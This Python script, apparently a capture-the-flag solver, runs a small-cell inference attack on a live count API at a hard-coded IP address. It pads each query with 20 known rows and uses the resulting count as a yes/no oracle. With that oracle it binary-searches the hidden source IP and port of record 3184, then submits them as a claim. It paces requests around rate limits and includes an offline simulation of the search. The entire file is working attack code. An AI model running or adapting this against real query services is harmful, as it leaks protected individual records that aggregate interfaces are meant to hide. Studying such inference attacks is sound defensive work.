import json, sys, time, urllib.request, urllib.error, random
BASE="http://54.180.3.100:32508"; LEAK=3184; PAD=20
def api(path, body=None):
    req=urllib.request.Request(BASE+path, method="POST" if body is not None else "GET")
    req.add_header("Content-Type","application/json")
    try:
        with urllib.request.urlopen(req, data=json.dumps(body).encode() if body is not None else None, timeout=20) as r:
            return json.loads(r.read())
    except urllib.error.HTTPError as ex:
        try: return {"_http":ex.code, **json.loads(ex.read() or b"{}")}
        except Exception: return {"_http":ex.code}
def solve(match):
    """match(cond_dict)->bool : does leak event satisfy cond (extra conditions on id 3184 clause)"""
    ip=0
    for k in range(1,33):
        cand=ip                      # bit k-1 (from MSB) = 0
        cidr="%d.%d.%d.%d/%d"%((cand>>24)&255,(cand>>16)&255,(cand>>8)&255,cand&255,k)
        if not match({"src_ip":cidr}): ip |= 1<<(32-k)
    lo,hi=0,65535
    while lo<hi:
        mid=(lo+hi)//2
        if match({"src_port":[lo,mid]}): hi=mid
        else: lo=mid+1
    return "%d.%d.%d.%d:%d"%((ip>>24)&255,(ip>>16)&255,(ip>>8)&255,ip&255,lo)
def sim():
    for _ in range(5):
        ip=random.getrandbits(32); port=random.randint(1024,65535); n=[0]
        def match(c):
            n[0]+=1
            if "src_ip" in c:
                a,l=c["src_ip"].split("/"); l=int(l); p=[int(x) for x in a.split(".")]; base=(p[0]<<24)|(p[1]<<16)|(p[2]<<8)|p[3]
                return (ip>>(32-l))==(base>>(32-l))
            lo,hi=c["src_port"]; return lo<=port<=hi
        r=solve(match); exp="%d.%d.%d.%d:%d"%((ip>>24)&255,(ip>>16)&255,(ip>>8)&255,ip&255,port)
        print("sim", "ok" if r==exp else "FAIL", n[0])
def live():
    sess=api("/api/session",{})
    print("SESSION", json.dumps(sess)[:300], flush=True)
    S=sess["session"]; last=[0.0]
    def match(c):
        wait=27.6-(time.time()-last[0])
        if wait>0: time.sleep(wait)
        cl=[{"id":[1,PAD]}, {"id":[LEAK,LEAK], **c}]
        while True:
            r=api("/api/count",{"session":S,"any_of":cl}); last[0]=time.time()
            print(time.strftime("%H:%M:%S"), c, "->", r, flush=True)
            if "_http" in r:
                if r["_http"] in (429,503): time.sleep(5); wait=27.6; continue
                raise SystemExit("http error")
            break
        cnt=r.get("count")
        if cnt==PAD+1: return True
        if cnt==PAD: return False
        raise SystemExit("unexpected count %r"%(r,))
    ans=solve(match)
    print("ANSWER", ans, flush=True)
    time.sleep(max(0,27.6-(time.time()-last[0])))
    r=api("/api/claim",{"session":S,"src":ans}); print("CLAIM", r, flush=True)
    open("/tmp/gk/smallcells_claim.json","w").write(json.dumps(r))
if __name__=="__main__": {"sim":sim,"live":live}[sys.argv[1]]()
